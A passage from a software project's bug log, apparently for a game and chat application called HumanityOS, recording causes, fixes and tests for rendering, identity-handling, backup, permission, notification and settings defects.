(Earth's air from the shipped earth.ron, the Sun 20.6 degrees down, the Moon 39.6 up: the camera's
sun shut, the Moon at full strength, and through the dome's grey the Moon gets the line's own
transmittance channel for channel; red: "from the ground at night the Moon is lit at strength
0.000, colour [0.0, 0.0, 0.0]: drawn black"),
`each_drawn_material_takes_the_sun_its_bodies_need` (red: "4 materials drawn, 0 given a sun") and
`the_shader_lights_a_sky_body_with_its_own_sun` (red: "80-fragment-shared.wgsl has no fn
body_sun()").

**Seen in the running game, 2026-10-21 about 17:35 and 18:20 UTC** (probe rig, Silverdale at the
Moon's transit, local 20.3 h, the Sun about 22.5 degrees down, the Moon 42 degrees up due south,
about 124.5 degrees east of the Sun, 78% lit; the vantages are written for the moment of the run by the
scratchpad's `skybodies/gen_night_moon.js`, because the Moon's place depends on the date): before,
a black disc, the brightest 5% of the pixels round it at luminance 26 (the orbit lines); after, a
waxing gibbous Moon lit on the right, toward the west where the Sun set, its terminator on the
left, the brightest 5% at luminance 156, slightly warm (rgb 166, 155, 136) through 1.5 airmasses.
The planets in the evening sky, black dots before, are lit too.

**Still not right, found on the way:**

- Every body is turned by EARTH's spin (the celestial loop's one `rotation` and `rot_d` for all of
  them), so the Moon is not tidally locked: the face it shows turns with Earth's day.
- The atmosphere dome hides the Moon like the stars: its alpha is raised to 0.985 by day and by
  the sky's brightness at twilight (`30-atmosphere.wgsl`, the star-occlusion rule), so the daytime
  and twilight Moon, which is plainly visible in life, is nearly invisible.
- Weather fog on the dome changes its colour but not its alpha, so at night the stars, and now
  the Moon (no longer hazed by `aerial_apply`), show through fog that should hide them.
- Another body's cloud deck and atmosphere (Earth's, seen from the Moon's night side) still take
  the camera's day factor: those materials are not given a sky body's sun.
- By reading the code, not yet seen in a picture: the frame body itself, seen from low orbit
  while the frame lock holds it (below its blend altitude) over its night side, takes the
  camera's day factor across its whole disc, so the day side past the terminator would be drawn
  dark too.

**The follow-up, 2026-10-21 (all five, and two more seen on the way):**

- **Every body turns by its own rotation.** `cosmos::body_orientation` reads the IAU WGCCRE
  rotational elements now in `data/star_systems/sol.json` (`rotation` on the Sun, the eight
  planets but Earth, Pluto, Ceres and the Moon: the pole's right ascension and declination, the
  prime meridian W and the periodic terms, each body's source quoted with its date: NAIF
  pck00011.tpc of 2022-12-27, the transcription of the 2015 report, and for the Moon the 2006
  report's Table 2, read 2026-10-21), through the obliquity of J2000 (IERS 2010) into the ecliptic
  the orbits are in. A body with none turns at its catalog period about its orbit's pole. Earth
  keeps its game-clock spin. `planet_build::body_world_rot` is the one place a body's turn is
  read; the celestial loop gives every body its own `rot_d` and `rotation`, and the frame lock
  rides the locked body's turn (`frame_body_rot`, `EngineState::frame_lock_last_rot`, was the
  spin angle), so walking on the Moon holds its ground. The Moon's sub-Earth point now stays
  within its real optical libration (the model gives +-6.5 degrees in longitude, +-6.7 in
  latitude, unasked, from its eccentric orbit and tilted pole); physical libration is in the IAU
  terms too. The Moon's real near side (its albedo map is NASA-based) now faces Earth.
  Tests: `planet_build::body_rot_tests::the_moon_keeps_one_face_to_earth_whatever_the_hour`,
  `cosmos::orientation_tests` (3).
- **The daytime and twilight Moon shows.** The dome keeps its star rule everywhere but on the disc
  of the body seen through the camera's air (`key_lights::sky_disc`: the largest true-size,
  unfloored, non-frame body, the Moon; camera pad light0_spot), where its coverage is the plain
  transmittance, so the sky's light is added over the Moon and the Moon passes at its
  transmittance. The Shell pipeline blends premultiplied (`SHELL_TRANSPARENT_STATE`) so a disc
  pixel can carry the sky's light at the lower coverage; everywhere else the output is what the
  old divide-and-clamp delivered. Planets stay hidden by day like the stars (their discs are
  floored points). Test: `key_lights::sky_dome_tests::a_daytime_moon_shows_through_the_blue_sky`.
- **Fog hides the Moon and the stars.** The weather's share of the aerial layer's optical depth
  (`key_lights::fog_share`, camera pad light1_spot.y) covers what is behind the dome by
  exp(-tau * share); clear air adds nothing (its haze is the dome's own extinction). Test:
  `fog_hides_the_moon_and_the_stars_by_its_depth`.
- **Another body's clouds and air take the Sun.** `layer_sun()` (80-fragment-shared.wgsl, twin
  `key_lights::layer_sun_for`): a shell whose centre is the frame body's (camera pad light2_spot)
  keeps the camera's sun, any other takes the Sun before any air (light3_spot). The dome's
  in-scatter and the deck's four sun sites read it. Test:
  `another_bodys_clouds_and_air_take_the_sun_before_any_air`.
- **The frame body from low orbit.** Real, seen in the rig. Above the frame lock's co-rotation
  ceiling (the air's top, 100 km for Earth) the camera's sun eases to the plain Sun
  (`key_lights::camera_sun_release`, lib.rs beside the sun's tint), since the ground, sea, clouds
  and air each carry their own terminator. Test:
  `from_low_orbit_over_the_night_side_the_frame_body_is_lit_by_the_sun`.
- **The white point on the Moon's face was the HUD's crosshair**, not the sky: it sits in the
  middle of the screen, where a sky vantage aims. A showcase `hud` verb hides the HUD for a
  capture (`ipc::showcase_hud`, a sticky pin the rigs release), and the second white dot
  `hud::draw` painted over lib.rs's own is gone. Tests: `a_sky_capture_can_hide_the_hud`,
  showcase-pins.test.js.
- **The compass aboard** measured N from the camera's yaw, which aboard is in the hull's frame,
  so N sat at hull -Z, west along the orbit, and the real north read E. It now measures from
  `station::compass_north_yaw` (Earth's axis laid on the deck); on the ground nothing changes;
  in free space it draws no letters. Test: `station::tests::aboard_the_compass_points_to_earths_north_not_along_the_orbit`.

## BUG-213: Settings, Account offered Generate New Identity over a locked identity, destroying it (FIXED 2026-10-24, found 2026-10-24)

**Found by:** the independent review of the How-to "Back up your recovery phrase" (2026-10-24),
which checked each step against the code and found that its "no identity yet" problem described
a state the app reaches by default.

**Seen (in the code, not yet by a person):** the app opens with an encrypted identity LOCKED,
without asking for the passphrase, unless Remember on this device was chosen (config.rs, "no
modal on startup"). Settings, Account tested only whether the key was in memory
(`private_key_bytes.is_none()`), so a locked identity was shown as "No identity on this device
yet" with Generate New Identity. Pressing it made a new seed and opened Encrypt Your Private Key,
whose Encrypt Key wrote the NEW key over `encrypted_private_key` and saved: the real identity was
gone, and the person reading the how-to is the one who has not written its words down yet.

**Cause:** two states, "no identity here" and "an identity here, locked", shared one branch.

**Fix:**
- `identity_on_device` (None, Locked, Unlocked), and a Locked branch, `draw_locked_identity`,
  in settings.rs. It says the identity is on this device, locked, and shows the same Reveal
  recovery phrase gate as the unlocked section. The right passphrase also unlocks the identity
  through the passphrase prompt's own last steps (`apply_unlock_outcome`, now `pub(crate)`,
  including the documented 100k-to-600k vault migration).
- The two gates share their state (`seed_phrase`), so the next frame shows the words' cover
  without asking again. While the protected setup is on, its PIN comes first, as for an unlocked
  identity.
- Generate New Identity now appears only when nothing is on the device. Restore from Recovery
  Phrase says that it replaces the identity on the device whenever there is one.
- Two related lines now say what they cost, both in the same change:
  - The passphrase prompt's Skip is "Skip (not kept after the app closes)". It was "Skip (key
    unavailable)".
  - Key Encryption no longer says only "not encrypted". It says the identity is not kept on this
    device until a passphrase is set: from_gui_state never writes a plain key, and the keychain is
    read at launch only beside an encrypted one.

**Tests** (src/gui/pages/settings/identity_tests.rs, drawn headless and read back, each seen red):
- `a_locked_identity_is_never_shown_as_none`. Red with the Locked branch never taken: "a locked
  identity is offered Generate New Identity".
- `no_identity_is_still_offered_one`. Red with every identity not in memory taken as Locked:
  "with no identity, Generate New Identity is offered".
- `one_passphrase_unlocks_it_and_shows_the_cover`. The passphrase is typed and Unlock clicked as a
  person does it; a wrong one first. Red with the locked gate keyed apart from the unlocked one:
  "after the passphrase the words' cover is drawn".

**The website's twin, found the same day by checking the other mirror:**
- web/chat/crypto.js asks for the passphrase of an identity it holds only wrapped. That happens
  whenever IndexedDB has no copy, and on a browser without Ed25519 in WebCrypto it is every visit.
- A cancelled prompt or a wrong passphrase made and saved a new identity by itself, and the
  protected one was never asked for again.
- Now `unlockProtectedIdentity` asks until the identity opens. A wrong passphrase is told. A new
  identity is made only when the person presses Cancel on a choice that says what it costs (OK,
  the default, asks again). The protected copy is left where it was.
- Tests: scripts/tests/identity-unlock-web.test.js loads the real crypto.js in a VM, with the
  seed wrapped by its own deriveKeyFromPassphrase. Each test was seen red:
  - against the one-prompt version: "a cancelled prompt made a new identity" and "a wrong
    passphrase made a new identity";
  - with the choice's answer ignored: "it keeps asking".

**Still open (code notes from the same review, not fixed here):**
- The Copy button beside the words worked while they were covered: fixed the same day as BUG-214.
- A forgotten vault passphrase is a dead end for Remember on this device and Quick PIN users.
  Showing the words needs the passphrase, and so does Change Passphrase. The how-to now points
  them to Recovery through trusted people, set up while the app is open.

## BUG-214: the recovery phrase's Copy copied the words while they were covered (FIXED 2026-10-24, found 2026-10-24)

**Found by:** the same independent review as BUG-213, as a code note.

**Seen (in the code):** the phrase cover shows the words only after a 3-second hold, so that a
stray click never shows them (operator, 2026-10-16). But the Copy button beside them was drawn
and worked while they were covered, so one stray click put the whole phrase on the clipboard.
This was so in Settings, Account on the desktop, and in three places on the website: the
Settings phrase window's two Copy buttons, and the chat intro's Copy.

**Fix:**
- Desktop: `phrase_cover::words` returns whether the words are shown, and Settings draws Copy only
  then.
- Website: `HosPhraseCover.words(host, phrase, { onChange })` calls `onChange(shown)` each time the
  cover is drawn. chat-profile.js and chat-onboarding.js hide their Copy buttons while the words
  are covered, and a click on a hidden one copies nothing.

**Tests** (each seen red):
- `settings::identity_tests::the_words_copy_is_there_only_while_they_are_shown`. Held for the
  cover's 3 seconds, one more Copy appears. Red against the box before the fix: "covered, the
  phrase box draws no Copy; shown, it does".
- phrase-cover-web.test.js, "a Copy beside the words follows the cover". Red with render() not
  calling it.
- phrase-cover-web.test.js, "the intro's Copy is there only while the words are shown". Red
  against the intro before the fix: "covered, Copy is not there".

## BUG-215: the half-hourly hot backup emptied the log under continuous backup, and the relay answered every read with "disk I/O error" (FIXED 2026-10-27, found 2026-10-26)

**Seen:** the operator could not see #general or #announcements on united-humanity.us from
public.guide. `/health` said `total_messages: 0` (2,595 the evening before), and the relay log had
52 "disk I/O error" lines from 11:54 UTC on 2026-10-26 (messages, profiles, reactions, name
checks, the relay's own 6-hourly VACUUM INTO). The database file itself was whole: read with the
sqlite3 tool it held 2,600 messages. `relay.db-shm` was missing and `relay.db-wal` was 0 bytes.

**Cause:** `humanity-backup-db` (every 30 minutes, `scripts/humanity-backup-db.sh`) ran
`sqlite3 "$DB_PATH" ".backup ..."`, a READ-WRITE connection. A sqlite3 that closes while it is the
last connection checkpoints the write-ahead log and deletes the -wal and -shm files. That was
harmless until continuous backup (turned on 2026-10-25) took over checkpointing and reads the log
directly: the relay logged "the log was emptied by something other than the backup" at 00:21,
01:22, 03:24 and 05:55 UTC, each a run of the timer, and after the last one its connections lost
their shared-memory file and every read failed until restart.

**Fix:** the script opens the source read-only, `sqlite3 "file:$DB_PATH?mode=ro" ".backup ..."`.
A read-only connection cannot checkpoint, so it never truncates or deletes the log. The deploy
workflow installs the script and restarts the relay on the push.

**Confirmed 2026-10-27:** after the deploy (c8484dd46) the relay came back at 00:14:10 UTC with
federation linked again and continuous backup resuming its generation; the first hot backup under
the read-only script, at 00:34:33 UTC, made its copy (13.4 MB) and left relay.db-wal and
relay.db-shm in place, with no "emptied by something other" and no "disk I/O error" since.

**Why it ran twelve hours unnoticed, fixed 2026-10-30:** `/health` answered `"status": "ok"` with
`total_messages: 0` when the database could not be read (`message_count().unwrap_or(0)`), so the
off-box uptime check (wants "status":"ok") and the watchdog (wants HTTP 200, restarts the relay
otherwise) both saw a healthy server. It now answers 503 `"status": "degraded"` (`health_report`
in src/relay/mod.rs, test `an_unreadable_database_is_degraded_not_ok`, red against the old
answer), so the watchdog restarts the relay after two failed checks, about four minutes.

**Still to check:** why the relay held no connection at those moments (a pool that closes idle
connections would leave the backup as the last one), and whether continuous backup should
detect a missing -shm and reopen instead of failing every read. Neither the backup stream's tests
nor the hot backup's ran the two side by side.

## BUG-216: game recipes taught unsafe food handling (PARTLY FIXED 2026-10-30, found 2026-10-30)

**Found by** the quest-chain design (`docs/design/quest-chains.md`, section 3.5), reading the
existing data against primary sources. HumanityOS teaches real skills through the game, so a recipe
that shows an unsafe method teaches it.

- **Canning low-acid food on a stove** (`cook_canned_food`: potatoes and carrots, station
  `stove_0`). Low-acid food is only safe canned in a pressure canner (USDA, National Center for
  Home Food Preservation); a boiling pot cannot reach the temperature that kills botulism spores.
  FIXED in words: the recipe's description now says so. STILL OPEN: the recipe should need a
  pressure canner, which the game does not have yet; it comes with the Food chain's Can branch
  (quest-chains.md, section 4).
- **Soup and stew made canned food** (`cook_soup`, `cook_stew` output `canned_food_0`) though
  `soup_vegetable_0` and `stew_meat_0` exist. FIXED: they make soup and stew.
- **Dried meat's note** said "165 F for wild game"; the sources support 160 F for meat and 165 F
  for poultry. FIXED.
- **The cold storage zone** was described as "Refrigerator range" while running to 8 C; FDA says a
  refrigerator holds 4 C (40 F) or below. FIXED in words. Whether the zone itself should end at 4 C
  (a spoilage change) goes with the Food chain's Keep It branch.
- **`purify_water`** takes `water_bottle_0` and makes `water_purified_0`, and what the bottle holds
  is never said to be unsafe; **`water_tester_0`** never says what it detects. OPEN: both are
  replaced by the water-contents model of the Water chain's rung 1 (quest-chains.md, section 4.1).

Every fact here still needs the teaching-data refutation pass before the chains that use it ship.

## BUG-217: a task made in the desktop app is never saved, and vanishes on reconnect (FIXED 2026-11-02, found 2026-10-30)

**Found by** the Tasks page agent (2026-10-30) while turning the Learn by doing panel into suggested
cards. Native tasks have never been saved anywhere: `GuiState::tasks` lives only in memory, and when
the server's task list arrives (`src/engine/frame_ws_poll.rs`, `task_list_response` and `task_list`,
about line 1262 and 1365) it REPLACES the local list. So a task made in the desktop app, including
one made with a suggested card's "Add to my tasks", is gone after a reconnect or a restart, and the
suggestion card comes back. (The suggested cards' step ticks do survive: they are kept in
config.json.) The web board is the server's shared board, and its "Add to my tasks" opens the New
Task form so the person creates it there. The fix is a decision: a person's own tasks are Real-side
data (docs/design/two-realities.md), so they belong on the device (and in the person's E2EE backup),
not merged blindly with a server's shared board; the native page should keep its own tasks, saved
locally, and show a server's shared board beside them.

**Direction decided 2026-11-02** (the operator, asked whether members may add board tasks, BUG-221): "You mean tasks, like in the task list page? Do we have two types of tasks, like private user tasks and public tasks? Should we have more? People should be able to add tasks to their own account that share between their devices but, they shouldn't have to share it with the server. I'm not really sure how we should implement this.  Let's go with the safest option for users and the server." So: a person's own tasks are theirs, kept on their device and shared only between their own devices, never readable by a server; a server's shared board keeps BUG-221's rule (moderators and admins create, change and assign; verified people, donors, moderators and admins comment). The plan for the kinds of task (own, shared with people I choose, a server's board) is to be written before the fix is built.

**FIXED 2026-11-02** (docs/design/tasks.md, rung 1, both apps): a person's own tasks ("My tasks")
are a list of their own, kept on each device encrypted with a key from the recovery phrase
(desktop `src/gui/mine_tasks.rs`, a file under `<data>/tasks/` written crash-safely; website
`web/shared/mine-tasks.js`, a record in the chat's own IndexedDB) and carried between the
person's devices as sealed notes to themselves in their own mailbox, the block list's own way, so
no server can read them. The server's list fills the board's own list (`GuiState::board_tasks`,
`pages/tasks.rs take_board_list`) and never touches them; the page shows the two side by side.
Add to my tasks makes one of them in one click in both apps. Tests: desktop
`a_mine_task_survives_the_servers_list_and_a_restart` (`src/engine/mine_tasks_tests.rs`), seen
red with `take_board_list` putting the server's list in place of the tasks made here (today's
code before the fix): "the server's list left my own tasks alone"; website
`scripts/tests/tasks-mine-web.test.js` ("BUG-217: ..."), red on HEAD's web/: "no server form
opens". Also proved: no word of a task of mine reaches a server, and a task made on one device
arrives on the person's other device and never on anyone else's (both apps).

**The chain link, for whoever saves them (2026-10-30, the seams review):** the website links a task
to its chain by a `chain:<id>` label in the task's labels (a JSON-array string on the server); the
desktop now reads that label into `GuiTask::chain` and hides it from the shown labels
(`pages/tasks.rs` `task_from_server`). A desktop task saved to the server must carry its chain the
same way, as that label, or the website will not know it.

## BUG-218: notifications ignored the person's switches and put message text in notices (FIXED 2026-10-30, found 2026-10-30)

**Found by** the notification system's plan (`docs/design/notifications.md`, section 1), reading
every place that already notified before building on them.

- **The relay's mention push** (`src/relay/relay.rs`) carried the first 100 BYTES of the line
  (`&content[..100]`): a public room's text in a notice by default, and a slice that panics the
  sender's socket task when byte 100 falls inside a letter (any line of over 100 bytes with a
  non-ASCII letter there, mentioning someone who is offline). FIXED: the push says
  who mentioned you and in which room, never the line.
- **Every Web Push ignored the person's switches** (DMs off, mentions off still pushed). FIXED:
  `Storage::wants_push` (`src/relay/storage/notification_prefs.rs`), test `a_push_needs_its_switch_on`.
  Quiet hours are by the person's own clock, which the server does not know: rung 4 of the plan.
- **The web chat's browser notices** fired for EVERY line in a background tab, with the first 100
  characters of the message (a DM's included), ignoring the synced switches, quiet hours and the
  Settings "Message Preview" switch (read by nothing). FIXED: only a DM or an `@mention`, by the
  shared rule (`web/shared/notify-rules.js`), showing who it is from unless the person chooses
  the message too; "Message Preview" removed for "A notice shows".
- **The desktop's mention ding** rang for any line CONTAINING the person's name, `@` or not ("Al"
  rang on "also"). FIXED: `@` and the whole name (`notifications::is_mention`, shared cases).
- **The web wrote quiet hours as "22"** and the desktop as "22:00" into the same server row; the
  web's Settings also showed a midnight start (0) as 22. FIXED: both write "22:00", both read both.

## BUG-219: a farm brought up to now outside the frame lost its fertilizer draws (FIXED 2026-10-31, found 2026-10-31, never in a release)

**Found by** the critic's seam review of the day's merges (farm clock rung 2, ca2c984c4), not
operator-reported. Main only: no tag contains it.

- **What happened.** Rung 2 of the farm clock (`docs/design/farm-clock.md`) advances each grow
  area on its own turn, so a reader that needs the garden as it is now (the Garden page, the
  plant meshes, every save) calls `farming::settle` first. The farm draws fertilizer from home
  storage only through the frame's stock window (`publish_home_stock` before the systems tick,
  `take_consumed_home_stock` after it, in lib.rs). A settle run outside that window drew from a
  copy nobody took back: the crops were fed and the containers kept the fertilizer. The save
  settled the whole farm on its own frame too, a spike of about 10 ms on every autosave with the
  showcase garden.
- **Fixed** (the Garden views merge, 2026-10-31): `engine::stock_piles::settle_farm` and
  `settle_farm_areas` open the stock window around a settle and take back what it drew, exactly
  once, and open nothing when there is nothing to settle; the Garden mirror and the plant meshes
  use them. The save no longer settles: it writes what each area still owes
  (`WorldSave::farm_owed`) and the load owes it again (`clock::hand_over_resume`). Tests: the
  settle's draws leave the containers ("what the settle drew left the containers") and the save
  carries what each area owed (`src/save_load_farm_tests.rs`), each seen red first. Outputs were
  already safe: harvests are commands, which run inside the tick.
- **Lesson.** Anything that runs a system's body outside the frame's tick must also bring that
  frame's publish-and-take windows with it, or what it consumes or produces goes nowhere.

## BUG-220: closing into the tray left a call and the microphone running, and the banner showed on a broadcast (FIXED 2026-10-31, found 2026-10-31, never in a release)

**Found by** the critic's review of notifications rung 2 part 2 (22983c236), not operator-reported.
Main only: no tag contains it.

- **The call.** With "Closing the window keeps HumanityOS running in the tray" on, closing during
  a voice room or a 1:1 call hid the window but left the call: the voice session is started,
  stopped and drained only in the drawn frame, and the hidden tick still fed peers' voice in.
  The microphone stayed open, the person stayed in the room for everyone else, a peer's hang-up
  and an outgoing ring's timeout were not acted on, and in the open-mic modes about 5 s of queued
  sound went to every peer when the window came back. FIXED: hiding leaves the room, hangs up and
  cancels a ring through the same paths as the person's own buttons (`chat::leave_all_voice`,
  `modals::hang_up_call`, `cancel_outgoing_call`), stops the session and clears both voice
  queues; the "still running" notice says the call ended. Tests
  `hiding_leaves_every_call_and_voice_room`, `the_hidden_tick_never_starts_or_feeds_voice`, and
  `just verify-tray`'s `voice_left` link, each seen red first.
- **The banner.** The new in-world banner is painted in the HUD, and the Live broadcast captures
  the window after the HUD is painted, so a DM while streaming showed the sender (and, with "name
  and text", the message) to every viewer. FIXED: no banner while broadcasting
  (`no_banner_on_a_broadcast_window`).
- **Also from the same review:** a Commons room bridged by two linked servers notified twice
  (now one conversation, `commons:<room>`); on Wayland and on Linux with no tray host the window
  could hide with no way back (closing quits there now); a rig with its tray on could take the
  operator's notice clicks (a script's instance serves clicks only with HUMANITY_TRAY_CLICKS=1).
- **Lesson.** Hiding a window is leaving: everything the drawn frame keeps alive (voice,
  capture, timers) must be stopped or moved into the hidden tick on purpose, never left to stop
  by itself when frames stop.

## BUG-221: anyone signed in could create or edit any board task, which rung 3 would have made a way to page anyone (FIXED 2026-11-01, found 2026-11-01; the raw handlers date from the v0.6.0 refactor, 056aa0ee1)

**Found by** notifications rung 3's plan (docs/design/notifications.md, section 11), reading the task
routes before making a task's change notify its assignee. Not operator-reported. **Found again,
independently, the same day** by the warnings-to-zero agent (PRIORITIES TIER 0 item 14):
`handle_raw_task_update` never read its `my_key` parameter, an unused-variable warning this PC's
`RUSTFLAGS=-Awarnings` had hidden until 2026-11-01, and asking why a handler ignores who is asking
led to the same hole. The two fixes were merged into one (main's).

- **The hole.** The chat's enum handlers for `task_create`, `task_update` and `task_move` ask for a
  moderator or an admin, but `src/relay/relay.rs` matches `task_create`, `task_update` and
  `task_comment` as RAW messages first (`handle_raw_task_*` in
  `src/relay/handlers/msg_handlers.rs`), so the enum checks never ran for them, and the raw
  handlers checked nothing. Anyone with a signed-in socket could add a task or change any task's
  title, status, priority and assignee; anyone could comment. The website's Tasks page sends
  exactly these raw messages.
- **Why it mattered now.** From rung 3 a task given to someone, or changed while it is theirs,
  sends them a notice and a Web Push, so the hole would have let anyone page anyone, repeatedly.
- **FIXED.** The raw handlers ask for what their enum twins ask, through one pair of answers
  (`may_edit_tasks`: a moderator or an admin; `may_comment_on_tasks`: verified, a donor, a
  moderator or an admin), used by the enum handlers too. The raw `task_create` also caps the
  description as its twin does, and keeps the assignee and project the form sends (it dropped
  both). Test `the_board_asks_for_a_role_and_a_given_task_tells_its_assignee`
  (`src/relay/handlers/task_notice_tests.rs`), seen red with the role check taken out of
  `handle_raw_task_update` ("no role: the task is unchanged"). The warnings agent's tests
  (`src/relay/handlers/msg_handlers_task_rules_tests.rs`) cover the other raw paths against the
  same answers: a member's raw update (status, title, priority and assignee all at once), raw
  create and raw comment change nothing and are told why, and an admin's update and create and a
  verified member's comment still go through; seen red with the checks taken out (the member's
  update changed all four fields, the member's create made a second task).
- **Lesson.** When a message type is matched in two places, the first match is the only one that
  runs: a check on the second is dead code that reads as protection. Look for the raw match before
  trusting an enum handler's guard. And a warning that a handler never reads its `my_key` (or any
  parameter that names who is asking) is worth reading as a question about permissions, not as
  tidying: here it was the whole bug.

## BUG-222: the full lib tests froze for two hours beside the operator's GPU game, silently (FIXED 2026-11-01, found 2026-11-01)

**Found by** the orchestrator, verifying the warnings-to-zero merge on main (dde580edd): `node
scripts/lib-tests.js` stopped at about 3,852 of 5,584 at 19:18 and was still "running" at 21:15,
the test program using about 0.85 of a core all the while (1 h 42 min of CPU in two hours), with no "has been running for over 60 seconds" line for
whatever hung. helldivers2.exe was running when the chain started. Stopped by hand; the same test
program then passed 5,364 (220 ignored) in 232 s with the game closed. Not operator-reported, but
he noticed the "2+ hour task".

- **Where it stopped.** In name order the run was at the renderer's tests, where
  `renderer::scene_target::tests` opens a real GPU device in three tests that run in every full
  run (the other device tests are `#[ignore]`d). The test program had an "NVOGLDC invisible"
  window: the NVIDIA driver was loaded into it. That the driver is what blocked was not proven (no
  dump was taken); that the stop was at the GPU tests, beside a GPU game, and gone without it, was
  measured.
- **Why it was silent.** libtest's main loop joins each finished test's thread BEFORE it prints
  that test's result, and prints its 60-second warnings from inside the same loop (library/test,
  Rust 1.99.1, read from the source). A thread that reports its result and then cannot exit
  (Windows runs every loaded DLL's per-thread cleanup as a thread exits, the GPU driver's
  included) stops every line after it. `scripts/tests/fixtures/lib-tests/tiny_suite.rs`
  `hangs_silently_when_asked` makes that hang on purpose with a thread-local whose destructor
  never returns: plain libtest printed two of five results and then nothing for 80 s, no warning.
- **FIXED.** (1) Before a run, `scripts/lib-tests.js` asks `scripts/lib/machine-guard.js` which of
  the operator's GPU-heavy programs run; when one does, every test that would open a device asks
  `humanity_core::test_gpu::may_use()` (crates/humanity-core/src/test_gpu.rs) first, before creating a `wgpu::Instance`, and
  returns early; the script names them in a GPU TESTS NOT RUN banner and records the pass without
  them, so the next full run on the same tree, once the game has closed, runs just those.
  `tests/gpu_test_gate_lint.rs` (in `just lints` and CI) holds every instance in test code to
  asking first; seen red on main's tree (all seven sites) and with one gate removed. (2) A run that
  prints nothing for 15 minutes is stopped and fails, naming the tests in flight (`--stall-min`).
  Tests in `scripts/tests/lib-tests-policy.test.js`, both seen red against main's runner.
- **Lesson.** A long-running task is not a live one: check its log's last write before believing
  it. And libtest's 60-second warning is not a hang detector: it cannot fire for a test that has
  finished but whose thread cannot exit.

## BUG-223: the chat's first-time wizard told new people their messages are encrypted; channel posts are public (FIXED 2026-11-02, found 2026-11-02)

**Found by** the front door design agent (2026-11-02), asking who can read #general before a read-only slice of it went on the front page (docs/design/front-door.md). Not operator-reported.
- **The claim.** web/chat/chat-onboarding.js, "What this means for you": "Nobody reads your messages, they're encrypted." True of direct messages (sealed sender), false for channel posts.
- **What is true.** The relay keeps channel posts as plain text and `GET /api/messages?channel=<name>` (src/relay/api.rs `get_messages`) checks no key or signature: anyone on the internet can read any channel's posts, with each poster's public key, display name, words and exact time, limited only by the per-address rate limit. No channel can be members-only today.
- **FIXED (06ce44527).** The line says what is true, from the word source (`onboarding.wizard_messages_privacy`): direct messages are sealed so only the two people can read them; channel posts are public, readable by anyone, even without signing up. The file's word budget dropped 92 -> 91.
- **Decided and built (2026-11-02, docs/design/chat-access.md rung 1):** the operator, "Agreed", to a read level and a post level per channel, new channels members-only, an admin opening a channel to everyone. The relay serves a channel not open to Anyone only to a member's signed read (`src/relay/chat_access.rs`); a visitor reads an Anyone channel's posts made since it opened, without keys; every socket is sent only the lines it may read; a line from below Verified holds one link and no attachment; @everyone and @here are for moderators and admins. #general and #announcements read at Anyone, every other channel at Members, from the upgrade on. The robots.txt landed with the front door (`web/robots.txt`).
- **Lesson.** A promise in an onboarding screen is a security claim: check it against the code the way docs/reference/cryptography.md is checked.

## BUG-229: Server Settings > Channels' Create and Delete did nothing (FIXED 2026-11-02, found 2026-11-02)

**Found by** the chat access agent (2026-11-02), replacing that table's Read-only tick with the two level pickers. Not operator-reported.
- **The defect.** The desktop app's Server Settings > Channels sent `{"type":"channel_create"}` and `{"type":"channel_delete"}` over the socket. The relay has no such messages (no `RelayMessage` variant, no raw handler): each failed to parse, was logged as a deserialization warning and dropped, while the app said "creation requested" or "deletion requested". A channel could be made or removed only with the slash commands or the website.
- **FIXED.** Create sends `/channel-create <name> [description]` and Delete `/channel-delete <id>` (`src/gui/pages/server_settings.rs` `draw_channels_admin`, through `send_slash`, as its Up and Down already did), the commands the relay handles and the website's cog menu sends. The new-channel row lost its Read-only, Voice and Federated ticks, which nothing ever carried: a new channel reads and posts at Members and has voice on; its row sets the rest once it is made.
- **Lesson.** A button that sends a message is only as good as the receiver: grep the relay for the message type before trusting a "requested" line.

## BUG-225: Settings > Appearance > Font Size changes nothing (FIXED 2026-11-03, found 2026-11-02)

**Found by** the Characters page agent (2026-11-02), measuring whether the page's text reads on the operator's display (a 65-inch TV at 2560x1440, read from a sofa). Not operator-reported.
- **The defect.** `settings.font_size` is saved and loaded and read nowhere else: moving the slider changes no text anywhere in the desktop app.
- **Why it matters now.** On a 65-inch screen at 2560x1440 seen from about 2.5 m, small text looks about 0.58 times its size on a 27-inch desk monitor (the geometry is in docs/design/top-menu-and-game-pages.md section 5); the front door design found a headline at 100% is about half Microsoft's TV-distance minimum (docs/design/front-door.md section 3.2). The one setting meant to fix that does nothing.
- **FIXED (2026-11-03): the Font Size is egui's zoom factor for the whole desktop app** (`src/gui/font_size.rs`). The setting is a percent, 100 to 200 (WCAG 1.4.4's 200%), and `font_size::before_frame` sets it on the main window's context just after `take_egui_input`, before the pass measures anything (`src/lib.rs`), so every page, the top row, the bottom strip, popups and the HUD grow together, words, buttons, rows, gaps and icons alike. It takes effect on the next frame and is saved like every setting; an old config's point size (10 to 24) loads as 100%. The slider applies its size when it is let go (applied during the drag, the slider's place under the pointer moves and feeds back into the drag), and shows the percent it will land on. Ctrl+Plus and Ctrl+Minus step it by ten and Ctrl+0 puts it back to 100%, taken out of the frame's input before the pass; egui's own built-in keyboard zoom, which was on and unsaved (so Ctrl+Plus already zoomed the app until the next restart), is off. Listed in the F1 keymaps and on Settings > Controls.
- **Why the zoom, not the theme's text sizes.** The theme's four sizes reach only the text drawn with them: egui's own text styles (every plain `ui.label`), about 90 sizes written as numbers, and every height, gap and icon in points would stay, so larger words would spill out of rows that did not grow and the menus would not grow with the page (navigation.md section 7's first need). The theme is also shared with the in-world screens and edited by Settings > Widgets > Fonts, so a scaled theme would change every wall screen and could be saved back with the scale baked in. The zoom is how egui already scales for a high-density screen, so the code that turns points into pixels already reads `pixels_per_point`.
- **What it does to each part, at 150% and 200%.** The HUD is drawn on the main context: it grows with everything else, and its world markers project into `ctx.screen_rect()` (points), so they stay on their targets. The in-world screens do NOT change: each has its own context at one pixel per point, and its built-in keyboard zoom is now off too (a wall screen is a thing in the world that a person reads by walking up to it, laid out for its own pixels, and in a shared world it should look the same to everyone in front of it). The Maps page records `pixels_per_point` with its canvas, so its world layer is rendered at the canvas's full pixel size (sharp, not stretched) while its labels grow. The dev IPC's pointer verbs take window pixels and divide by the live `pixels_per_point`, and `find` multiplies back, so a rig's coordinates still land; rigs run at 100% anyway (`scripts/rig-graphics.js` never copies `font_size` into a rig). The snapshots draw at the demo state's 100% unless one asks for a size (`render_page_png_at`), so `just snapshots` draws exactly what it did.
